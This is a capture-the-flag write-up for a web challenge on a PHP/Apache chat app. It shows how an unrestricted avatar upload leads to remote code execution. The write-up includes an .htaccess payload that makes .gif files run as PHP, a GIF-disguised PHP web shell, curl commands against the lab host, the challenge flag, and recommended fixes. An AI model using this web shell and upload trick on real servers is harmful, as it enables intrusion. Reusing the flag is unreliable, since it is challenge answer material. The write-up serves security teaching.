# OldSchool — Unrestricted File Upload to RCE

**Platform:** WEBVERSE 2026  
**Category:** Web Exploitation  
**Vulnerability:** Unrestricted File Upload / Apache Configuration Abuse  
**Technology:** PHP / Apache  
**Impact:** Remote Code Execution (RCE)  
**Flag:** `WEBVERSE{d414c2137335854f06d49d5fb399a8b9}`

---

## 1. Challenge Overview

OldSchool is an old-style PHP chat application called ChatterBox 2001.

The application provides an avatar upload feature where users are supposedly restricted to uploading GIF and JPG images.

The objective was to investigate the upload functionality and determine whether the server properly validated uploaded files.

## 2. Reconnaissance

I started by inspecting the avatar upload form.

The HTML contained:

```html
<form action="/upload.php" method="post" enctype="multipart/form-data">
    <input type="file" name="avatar">
    <input type="submit" value="Upload!">
</form>
```

The form submitted uploaded files to:

```text
/upload.php
```

I tested several file types to understand the application's validation behavior.

Unexpectedly, the application accepted:

- `.txt`
- `.php`
- Other arbitrary file extensions

I also discovered that uploaded files were stored under:

```text
/uploads/
```

using their original filenames.

Interestingly, directly uploading a PHP file did not immediately provide code execution because PHP files in the upload directory were initially served as static content.

This suggested that another server-side configuration weakness might be involved.

## 3. Identifying the Vulnerability

After examining the upload behavior, I identified that the application trusted the client-controlled filename.

The vulnerable PHP implementation resembled:

```php
$name = basename($_FILES['avatar']['name']);

move_uploaded_file(
    $_FILES['avatar']['tmp_name'],
    $dir . $name
);
```

There was no proper extension allowlist or server-side file type validation.

More importantly, the Apache server processed `.htaccess` configuration files inside the publicly accessible upload directory.

This created an opportunity to change how Apache handled uploaded file extensions.

## 4. Exploitation — Apache Configuration Abuse

The exploitation involved three stages.

### Step 1 — Upload a Malicious `.htaccess`

I created an `.htaccess` file containing:

```apache
AddType application/x-httpd-php .gif
AddHandler application/x-httpd-php .gif
php_flag engine on
```

This configuration instructed Apache to treat `.gif` files as PHP scripts, assuming the relevant PHP handler and directives were supported.

I uploaded the configuration file:

```bash
curl -F "avatar=@.htaccess" \
"https://a2998162-8469-oldschool-d90ca.mystery-challenges.webverselabs-pro.com/upload.php"
```

### Step 2 — Upload a PHP Payload Disguised as a GIF

Next, I created a file named `cmd.gif`.

Its content was:

```php
GIF89a
<?php
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?>
```

The `GIF89a` prefix made the file resemble a GIF, but the PHP code remained embedded inside it.

I uploaded the file:

```bash
curl -F "avatar=@cmd.gif" \
"https://a2998162-8469-oldschool-d90ca.mystery-challenges.webverselabs-pro.com/upload.php"
```

### Step 3 — Execute Commands

After uploading both files, I accessed the uploaded GIF with a command parameter:

```bash
curl "https://a2998162-8469-oldschool-d90ca.mystery-challenges.webverselabs-pro.com/uploads/cmd.gif?cmd=cat%20/flag.txt"
```

The server interpreted the uploaded GIF as PHP and executed the embedded command.

## 5. Retrieving the Flag

The command output revealed:

```text
WEBVERSE{d414c2137335854f06d49d5fb399a8b9}
```

## 6. Root Cause

The application had multiple security weaknesses:

1. No server-side extension allowlist.
2. Uploaded files retained their original client-controlled filenames.
3. No reliable content-based file validation.
4. Apache configuration files could be uploaded.
5. The upload directory was publicly accessible and allowed uploaded configuration to influence file handling.

Although direct PHP uploads were not executed initially, the ability to upload `.htaccess` allowed the attacker to change how another uploaded file was interpreted.

## 7. Recommended Fix

### Validate Uploaded Files

Use a strict server-side allowlist for permitted image types.

For example:

```php
$allowed = ['image/jpeg', 'image/png', 'image/gif'];

$finfo = new finfo(FILEINFO_MIME_TYPE);
$mime = $finfo->file($_FILES['avatar']['tmp_name']);

if (!in_array($mime, $allowed, true)) {
    die('Invalid image type');
}
```

Also verify the actual image structure and use server-generated filenames.

### Prevent Configuration File Uploads

- Explicitly reject `.htaccess` and other server configuration files.
- Disable Apache override permissions in upload directories.
- Store uploaded files outside the web root whenever possible.
- Configure the upload directory to serve files as static content only.
- Never allow user uploads to redefine server-side file handlers.

## 8. Key Takeaway

This challenge demonstrated how unrestricted file uploads can become Remote Code Execution when combined with Apache configuration abuse.

A file upload vulnerability is not limited to uploading executable scripts directly. Server configuration files can also change how uploaded content is interpreted.

**Never trust uploaded filenames, extensions, or configuration files.**

---

**Flag:** `WEBVERSE{d414c2137335854f06d49d5fb399a8b9}`
